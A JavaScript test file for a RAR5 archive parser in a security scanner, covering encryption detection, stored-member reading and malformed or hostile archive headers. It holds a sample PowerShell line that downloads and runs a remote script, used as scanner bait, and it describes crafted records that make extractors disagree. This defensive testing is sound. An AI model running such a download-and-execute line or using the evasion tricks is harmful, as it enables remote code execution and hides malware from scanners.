'use strict';
// ════════════════════════════════════════════════════════════════════════════
// rar5-renderer.test.js — which RAR5 members are encrypted and which are
// read (src/renderers/rar-renderer.js, `_parseV5`).
//
// A member's data is encrypted only when its extra area holds a file
// encryption record (type 0x01), or when the archive's headers are
// encrypted (an archive encryption header, after which nothing more of the
// listing reads). File flag 0x0004 says a CRC32 is present; it is not
// encryption. Stored members (method 0) are read, in solid archives too;
// compressed ones are listed as unsupported.
//
// The archives are built here (tests/helpers/rar5-builder.js), plus the
// libarchive test archive in examples/. Hostile input: extra records whose
// sizes lie, a crypt record cut short, an extra area larger than its
// header, flag combinations, data past the end, varints that overflow.
// Correctness only; time is measured in plain node by
// scripts/misc/exe_hostile.js.
// ════════════════════════════════════════════════════════════════════════════

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const { loadModules } = require('../helpers/load-bundle.js');
const R = require('../helpers/rar5-builder.js');

const REPO = path.resolve(__dirname, '..', '..');
const ctx = loadModules([
  'src/constants.js',
  'src/inner-files.js',
  'src/archive-analysis.js',
  'src/renderers/rar-renderer.js',
], { expose: ['RarRenderer', 'InnerFiles', 'PARSER_LIMITS'] });
const { RarRenderer, PARSER_LIMITS } = ctx;

const parse = (bytes) => new RarRenderer()._parse(bytes);
const plain = (x) => JSON.parse(JSON.stringify(x));
async function analyse(bytes) {
  const f = await new RarRenderer().analyzeForSecurity(bytes.buffer.slice(bytes.byteOffset, bytes.byteOffset + bytes.byteLength), 'a.rar');
  const members = await Promise.all((f._innerFiles || []).map(async (e) => {
    const d = e.skip ? null : await e.read();
    return { path: e.path, skip: e.skip || (d ? null : 'unreadable'), text: d ? Buffer.from(d).toString('latin1') : null };
  }));
  return { f, members };
}
const row = (m) => [m.path, m.skip];

test('file flag 0x0004 (CRC32 present) is not encryption: stored members are read', async () => {
  const a = R.archive([R.main(), R.file({ name: 'a.txt', data: 'hello one', crc: true }), R.file({ name: 'b.txt', data: 'hello two', crc: false, mtime: 1_700_000_000 })]);
  const p = parse(a);
  assert.deepEqual(plain(p.files.map(f => [f.path, f.encrypted])), [['a.txt', false], ['b.txt', false]]);
  const { members } = await analyse(a);
  assert.deepEqual(members.map(m => [m.path, m.skip, m.text]), [['a.txt', null, 'hello one'], ['b.txt', null, 'hello two']]);
});

test('a crypt record in the extra area makes that member encrypted, not its neighbours', async () => {
  const a = R.archive([R.main(),
    R.file({ name: 'plain.txt', data: 'visible', extra: R.htimeRecord() }),
    R.file({ name: 'secret.txt', data: Buffer.alloc(32, 0xaa), size: 18, method: 3, extra: Buffer.concat([R.htimeRecord(), R.cryptRecord()]) }),
    R.file({ name: 'stored-secret.txt', data: Buffer.alloc(16, 0xbb), extra: R.cryptRecord() }),
  ]);
  const { members } = await analyse(a);
  assert.deepEqual(members.map(row), [['plain.txt', null], ['secret.txt', 'encrypted'], ['stored-secret.txt', 'encrypted']]);
});

test('the method is bits 7-9 of the compression info; solid is bit 6', async () => {
  const a = R.archive([R.main({ solid: true }),
    R.file({ name: 'stored-solid.txt', data: 'stored in a solid archive', solid: true }),
    R.file({ name: 'compressed.bin', data: Buffer.alloc(12, 1), size: 12, method: 1 }),
    R.file({ name: 'compressed-same-size.bin', data: Buffer.alloc(12, 2), method: 5, solid: true }),
    R.file({ name: 'after.txt', data: 'last' }),
  ]);
  const { members } = await analyse(a);
  assert.deepEqual(members.map(row), [['stored-solid.txt', null], ['compressed.bin', 'unsupported'], ['compressed-same-size.bin', 'unsupported'], ['after.txt', null]]);
  assert.equal(members[0].text, 'stored in a solid archive');
});

test('an archive encryption header ends the listing and is said', async () => {
  const garbage = Buffer.alloc(200, 0x41);
  const a = R.archive([R.cryptHeader(), garbage], { end: false });
  const p = parse(a);
  assert.equal(p.encryptedHeaders, true);
  assert.equal(p.files.length, 0);
  const { f } = await analyse(a);
  assert.ok(f.externalRefs.some(r => /encrypted headers/.test(r.url || r.value || '')));
});

test('the libarchive stored example: its member is read', async () => {
  const a = new Uint8Array(fs.readFileSync(path.join(REPO, 'examples/archives/rar5-stored.rar')));
  const { members } = await analyse(a);
  assert.deepEqual(members.map(row), [['helloworld.txt', null]]);
  assert.match(members[0].text, /hello/i);
});

test('hostile: extra records whose sizes lie', async () => {
  // A record claiming more than the area holds, its type not crypt: the
  // walk stops, the member is read.
  const lying = R.record(0x03, Buffer.alloc(4), { size: 5000 });
  // Zero-size records, and a huge vint size.
  const zero = Buffer.concat([R.vint(0), R.vint(1)]);
  const huge = Buffer.concat([R.vint(2n ** 62n), R.vint(3)]);
  const a = R.archive([R.main(),
    R.file({ name: 'lying.txt', data: 'one', extra: lying }),
    R.file({ name: 'zero.txt', data: 'two', extra: zero }),
    R.file({ name: 'huge.txt', data: 'three', extra: huge }),
    R.file({ name: 'extra-size-lies.txt', data: 'four', extra: R.htimeRecord(), extraSize: 100_000 }),
  ]);
  const { members } = await analyse(a);
  assert.deepEqual(members.map(m => [m.path, m.skip, m.text]), [['lying.txt', null, 'one'], ['zero.txt', null, 'two'], ['huge.txt', null, 'three'], ['extra-size-lies.txt', null, 'four']]);
  // libarchive reads the zero-size record's next byte (1) as a crypt
  // record's type: that one is said to be read differently.
  assert.deepEqual(plain(parse(a).ambiguous.filter(x => /encrypted/.test(x.why)).map(x => x.path)), ['zero.txt']);
});

// A script that Loupe flags (never run): what a plain member would hold.
const PAY = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/s.ps1')\r\n";
const cr = R.cryptRecord();
const crLie = Buffer.from(cr); crLie[0] += 1;           // its size one past the area
const pattern = (f, re) => f.externalRefs.find(r => re.test(r.url || ''));

test('a crypt record RAR does not reach: read as stored, and said to be read differently', async () => {
  // RAR's tools stop at a record whose size runs past the area, or skip
  // an area whose size runs past the header, and extract the data as
  // plain; libarchive marks the member encrypted and refuses it. The data
  // is read, and the archive flagged medium.
  const shapes = [
    ['size one past the area', { extra: crLie }, /RAR reads its data as plain, libarchive as encrypted \(RAR stops before the crypt record, at a record whose size is 0 or runs past the area\)/],
    ['area larger than the header', { extra: cr, extraSize: 200 }, /RAR reads its data as plain, libarchive as encrypted \(RAR skips an extra area whose size runs past the header\)/],
    ['crypt behind a time record whose size lies', { extra: Buffer.concat([Buffer.from([0x7f]), R.htimeRecord().subarray(1), cr]) }, /RAR reads its data as plain, libarchive as encrypted/],
  ];
  for (const [name, o, re] of shapes) {
    const a = R.archive([R.main(), R.file({ name: 'run.ps1', data: PAY, ...o })]);
    const p = parse(a);
    assert.equal(p.files[0].encrypted, false, name);
    assert.match(p.ambiguous[0].why, re, name);
    const { f, members } = await analyse(a);
    assert.deepEqual(members.map(m => [m.path, m.skip, m.text]), [['run.ps1', null, PAY]], name);
    const row = pattern(f, /Read differently by different extractors \(1\): run\.ps1: /);
    assert.equal(row && row.severity, 'medium', name);
    assert.ok(['medium', 'high', 'critical'].includes(f.risk), name);
  }
  // A well-formed crypt record: both say encrypted, nothing is flagged.
  const ok = R.archive([R.main(), R.file({ name: 'run.ps1', data: Buffer.alloc(48, 0xaa), extra: cr })]);
  assert.equal(parse(ok).files[0].encrypted, true);
  assert.deepEqual(plain(parse(ok).ambiguous), []);
  // A zero-size record before the crypt record: RAR stops there;
  // libarchive reads the crypt record's size byte as a type (0x30) and
  // fails. Plain, and nobody calls it encrypted.
  const zero = R.archive([R.main(), R.file({ name: 'run.ps1', data: PAY, extra: Buffer.concat([Buffer.from([0x00]), cr]) })]);
  assert.equal(parse(zero).files[0].encrypted, false);
  assert.equal(parse(zero).ambiguous.some(a => /encrypted/.test(a.why)), false);
});

test('the libarchive reading of the extra area, record by record', () => {
  const L = (extra, size) => plain(RarRenderer._rar5ExtraLibarchive(new Uint8Array(Buffer.concat([extra, Buffer.alloc(64)])), 0, size === undefined ? extra.length : size));
  assert.deepEqual(L(cr), { crypt: true, fatal: false, end: cr.length });
  assert.deepEqual(L(crLie), { crypt: true, fatal: true, end: 2 });
  assert.deepEqual(L(R.htimeRecord()), { crypt: false, fatal: false, end: R.htimeRecord().length });
  // A hash record of an unknown type, an owner name past the area, a
  // redirection target of 0 bytes: fatal.
  assert.equal(L(R.record(0x02, Buffer.concat([R.vint(1), Buffer.alloc(32)]))).fatal, true);
  assert.equal(L(R.record(0x06, Buffer.concat([R.vint(1), R.vint(200), Buffer.alloc(4)]))).fatal, true);
  assert.equal(L(R.record(0x05, Buffer.concat([R.vint(1), R.vint(0), R.vint(0)]))).fatal, true);
  // An area that ends before its records do, or past the file: fatal.
  assert.equal(L(cr, cr.length - 1).fatal, true);
  assert.equal(plain(RarRenderer._rar5ExtraLibarchive(new Uint8Array(cr), 0, 5000)).fatal, true);
  // Over 2 MiB: fatal at once.
  assert.equal(L(cr, 3 * 1024 * 1024).fatal, true);
});

test('hostile: names are bounded by their header, cut at 2,048 bytes, and budgeted', async () => {
  // N headers of 24 bytes whose name lengths each claim the rest of the
  // file: the first one's name runs past its header, and the walk stops
  // there, said, without decoding megabytes.
  const N = 4000, M = 1 << 20, HDR = 24;
  const total = 8 + N * HDR + M;
  const parts = [R.SIG];
  for (let i = 0; i < N; i++) {
    const at = 8 + i * HDR;
    const body0 = [2, 0, 0, 0, 0, 0, 0];
    const nameLen = total - (at + 4 + 1 + body0.length + 4);
    const v = Buffer.from([(nameLen & 0x7f) | 0x80, ((nameLen >> 7) & 0x7f) | 0x80, ((nameLen >> 14) & 0x7f) | 0x80, (nameLen >> 21) & 0x7f]);
    const padded = Buffer.concat([Buffer.from(body0), v, Buffer.alloc(HDR - 4 - 1 - body0.length - 4, 0x41)]);
    parts.push(Buffer.alloc(4), Buffer.from([padded.length]), padded);
  }
  parts.push(Buffer.alloc(M, 0x41));
  const big = new Uint8Array(Buffer.concat(parts));
  const t0 = Date.now();
  const p = parse(big);
  assert.ok(Date.now() - t0 < 2000);
  assert.equal(p.files.length, 0);
  assert.equal(p.stop.at, 8);
  assert.match(p.stop.why, /a header there is broken: the file name it claims \([\d,]+ bytes\) does not fit in it/);
  const { f } = await analyse(big);
  assert.ok(f.incomplete.some(x => x.what === 'the rest of the RAR listing' && x.severity === 'medium' && /1,144,576 bytes from byte 8 were not walked/.test(x.why)));
  // A 70,000-byte name inside its header: listed, cut at 2,048, flagged.
  const long = R.archive([R.main(), R.file({ name: 'L'.repeat(70_000) + '.ps1', data: PAY })]);
  const lp = parse(long);
  assert.equal(lp.files[0].path.length, PARSER_LIMITS.RAR5_NAME_MAX + 1);
  assert.equal(lp.longNames, 1);
  const lf = (await analyse(long)).f;
  assert.equal(pattern(lf, /longer than 2,048 bytes/).severity, 'medium');
  // Many 2,048-byte names: past the budget they are cut to 64 bytes, said.
  const blocks = [R.main()];
  for (let i = 0; i < 2100; i++) blocks.push(R.file({ name: String(i).padStart(2048, 'n'), data: 'x' }));
  const mp = parse(R.archive(blocks));
  assert.equal(mp.files.length, 2100);
  assert.ok(mp.namesCut > 0);
  assert.ok(mp.files.reduce((n, x) => n + x.path.length, 0) <= PARSER_LIMITS.RAR5_NAMES_TOTAL + 2100 * 66);
});

test('every way the listing stops early is said, with the bytes not walked', async () => {
  const hello = R.file({ name: 'a.txt', data: 'hello' });
  const tail = R.file({ name: 'run.ps1', data: PAY });
  const badHdr = Buffer.concat([Buffer.alloc(4), R.vint(2 ** 40), Buffer.from([2, 0])]);
  const cases = [
    ['a header size of 2^40', R.archive([R.main(), hello, badHdr, tail]), 'medium', /a header there claims 1,099,511,627,776 bytes \(RAR 5 headers are at most 2 MiB\)/],
    ['a first member whose data runs past the end', R.archive([R.main(), R.file({ name: 'a.txt', data: 'hello', dataSize: 2 ** 50 }), tail]), 'medium', /the data of member "a\.txt" claims 1,125,899,906,842,624 bytes, past the end of the file \([\d,]+ bytes are left\)/],
    ['bytes that are not a header', new Uint8Array(Buffer.concat([Buffer.from(R.archive([R.main(), hello], { end: false })), Buffer.from([0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff])])), 'medium', /not a header/],
    ['a header of size 0', new Uint8Array(Buffer.concat([Buffer.from(R.archive([R.main(), hello], { end: false })), Buffer.alloc(4), R.vint(0), Buffer.from('rest')])), 'medium', /size 0/],
  ];
  for (const [name, a, sev, re] of cases) {
    const p = parse(a);
    assert.ok(p.stop, name);
    assert.match(p.stop.why, re, name);
    assert.equal(p.stop.severity, sev, name);
    const { f } = await analyse(a);
    const row = f.incomplete.find(x => x.what === 'the rest of the RAR listing');
    assert.equal(row && row.severity, sev, name);
    assert.match(row.why, /bytes from byte [\d,]+ were not walked/, name);
  }
  // The block limit: info, with the bytes not walked.
  const blocks = [R.main()];
  for (let i = 0; i < PARSER_LIMITS.MAX_ENTRIES * 2; i++) blocks.push(R.service({ name: 'CMT', data: 'x' }));
  blocks.push(tail);
  const capped = parse(R.archive(blocks));
  assert.equal(capped.stop.severity, 'info');
  assert.match(capped.stop.why, /limit of 20,000 blocks/);
  // An end-of-archive header, then a member: data after the end, medium;
  // zero padding after it: a note, nothing unread.
  const after = new Uint8Array(Buffer.concat([Buffer.from(R.archive([R.main(), hello])), tail, R.endHeader()]));
  const ap = parse(after);
  assert.equal(ap.files.length, 1);
  assert.equal(ap.trailing.zero, false);
  const af = (await analyse(after)).f;
  const row = af.incomplete.find(x => x.what === 'data after the end of the RAR archive');
  assert.equal(row.severity, 'medium');
  assert.match(row.why, /^[\d,]+ bytes follow the end-of-archive header at byte [\d,]+/);
  const padded = new Uint8Array(Buffer.concat([Buffer.from(R.archive([R.main(), hello])), Buffer.alloc(512)]));
  const pf = (await analyse(padded)).f;
  assert.equal((pf.incomplete || []).length, 0);
  assert.ok(pattern(pf, /512 zero bytes follow the end-of-archive header/));
  // A whole archive: nothing said.
  const whole = await analyse(R.archive([R.main(), hello, tail]));
  assert.equal((whole.f.incomplete || []).length, 0);
});

test('an NTFS alternate stream is listed as file:stream and read; other service blocks are counted', async () => {
  const stm = R.service({ name: 'STM', data: PAY, extra: R.record(0x07, Buffer.from(':evil.ps1')) });
  const a = R.archive([R.main(), R.service({ name: 'CMT', data: 'a comment' }), R.file({ name: 'readme.txt', data: 'hello' }), stm,
    R.service({ name: 'QO', data: 'quick open' })]);
  const p = parse(a);
  assert.deepEqual(plain(p.files.map(x => [x.path, !!x.stream])), [['readme.txt', false], ['readme.txt:evil.ps1', true]]);
  assert.deepEqual(plain(p.services), { CMT: 1, STM: 1, QO: 1 });
  const { f, members } = await analyse(a);
  assert.deepEqual(members.map(m => [m.path, m.skip, m.text]), [['readme.txt', null, 'hello'], ['readme.txt:evil.ps1', null, PAY]]);
  assert.equal(f.metadata.Files, 1);
  assert.ok(pattern(f, /Service blocks, not listed: CMT \(archive comment\) × 1, QO \(quick open\) × 1/));
  // A compressed stream is listed as one Loupe does not unpack.
  const z = R.archive([R.main(), R.file({ name: 'x.txt', data: 'x' }), R.service({ name: 'STM', data: Buffer.alloc(8), size: 20, method: 3, extra: R.record(0x07, Buffer.from(':ads')) })]);
  assert.deepEqual((await analyse(z)).members.map(row), [['x.txt', null], ['x.txt:ads', 'unsupported']]);
});

test('hostile: flag combinations', async () => {
  const a = R.archive([R.main(),
    R.file({ name: 'dir', dir: true, data: '' }),
    R.file({ name: 'split.txt', data: 'part of a file', split: true }),
    R.file({ name: 'mtime-crc.txt', data: 'both', mtime: 0xffffffff, crc: true }),
    R.file({ name: 'size-lies.txt', data: 'abc', size: 3000 }),
    R.service({ name: 'CMT', data: 'a comment' }),
    R.file({ name: 'empty.txt', data: '' }),
  ]);
  const p = parse(a);
  assert.deepEqual(plain(p.files.map(f => f.path)), ['dir', 'split.txt', 'mtime-crc.txt', 'size-lies.txt', 'empty.txt']);
  const { members } = await analyse(a);
  assert.deepEqual(members.map(row), [['split.txt', 'unsupported'], ['mtime-crc.txt', null], ['size-lies.txt', 'unreadable']]);
});

test('hostile: stored data past the end of the archive is unreadable, not unsupported', async () => {
  const whole = Buffer.from(R.archive([R.main(), R.file({ name: 'big.txt', data: Buffer.alloc(4096, 0x41) })], { end: false }));
  const cut = new Uint8Array(whole.subarray(0, whole.length - 100));
  const { members } = await analyse(cut);
  assert.deepEqual(members.map(row), [['big.txt', 'unreadable']]);
});

test('hostile: varints that overflow, headers that lie', () => {
  const sig = Buffer.from(R.SIG);
  const cases = [
    Buffer.concat([sig, Buffer.alloc(4), Buffer.alloc(16, 0xff)]),
    Buffer.concat([sig, Buffer.alloc(4), R.vint(2n ** 60n), Buffer.alloc(32)]),
    Buffer.concat([sig, Buffer.alloc(4), R.vint(6), R.vint(2), R.vint(0x0003), Buffer.alloc(10, 0xff)]),
    Buffer.concat([sig, Buffer.alloc(4), R.vint(20), R.vint(2), R.vint(0x0002), R.vint(2n ** 62n), Buffer.alloc(40)]),
  ];
  for (const c of cases) {
    const p = parse(new Uint8Array(c));
    assert.ok(Array.isArray(p.files));
  }
});

test('hostile: thousands of members each with an extra area of thousands of records', () => {
  const extra = Buffer.concat(Array.from({ length: 2000 }, () => R.record(0x03, Buffer.alloc(0))));
  const blocks = [R.main()];
  for (let i = 0; i < 500; i++) blocks.push(R.file({ name: 'f' + i, data: 'x', extra }));
  const p = parse(R.archive(blocks));
  assert.equal(p.files.length, 500);
  assert.ok(p.files.every(f => !f.encrypted && f.data && f.data.length === 1));
});
